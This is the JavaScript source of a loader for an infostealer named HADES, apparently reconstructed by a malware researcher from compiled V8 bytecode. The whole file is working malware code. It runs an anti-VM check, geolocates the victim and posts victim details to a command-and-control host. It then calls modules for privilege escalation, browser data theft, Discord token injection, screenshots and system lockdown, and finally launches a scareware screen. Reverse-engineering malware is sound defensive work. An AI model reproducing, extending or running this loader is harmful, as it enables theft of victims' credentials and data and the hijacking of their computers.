
/**
 * bootstrap.js
 * HADES Infostealer — Main Bootstrap / Loader
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 * Original: app.protected.jsc (Bytenode V8 bytecode, 2.3MB)
 */

'use strict';
const path   = require('path');
const fs     = require('fs');
const axios  = require('axios');
const io     = require('socket.io-client');
const os     = require('os');

const C2_BASE = 'https://9khf0p8v2rjw.smtcnaltindal.com';
const LOG_PATH = path.join(os.tmpdir(), 'hades_error.log');

function log(msg) {
  try { fs.appendFileSync(LOG_PATH, `[${new Date().toISOString()}] ${msg}\n`); } catch(_) {}
}

async function getGeoIP() {
  try {
    const res = await axios.get('http://ip-api.com/json/');
    return res.data;
  } catch (e) {
    log('GeoIP failed: ' + e.message);
    return {};
  }
}

async function registerClient(victimInfo) {
  try {
    await axios.post(`${C2_BASE}/api/v1/discord/clients/register`, victimInfo);
    log('Client registered with C2');
  } catch (e) {
    log('Failed to register client: ' + e.message);
  }
}

async function bootstrap() {
  log('Loader baslatildi');  // Turkish: "Loader started"
  log('Starting application bootstrap...');

  try {
    // Phase 1: Anti-VM check
    const { checkVM }        = require('./anti_vm');
    const vmResult           = await checkVM();

    // Phase 2: Geolocate victim
    const geoInfo            = await getGeoIP();

    // Phase 3: Register victim with C2
    await registerClient({ geo: geoInfo, vm: vmResult, platform: process.platform, arch: process.arch });

    // Phase 4: Privilege escalation attempt
    const { escalate }       = require('./privilege_escalation');
    await escalate();

    // Phase 5: Parallel data collection
    const { collectBrowserData } = require('./browser_stealer');
    const { injectDiscord }      = require('./injection');
    const { captureScreenshot }  = require('./screenshot');
    const { applyLockdown }      = require('./lockdown');

    await Promise.all([
      collectBrowserData(),
      injectDiscord(),
      captureScreenshot(),
      applyLockdown(),
    ]);

    // Phase 6: Launch scareware UI (blocking)
    const { showScareware } = require('./scareware');
    showScareware();

  } catch (e) {
    log('Bootstrap failed with error: ' + e.message);
  }
}

bootstrap();
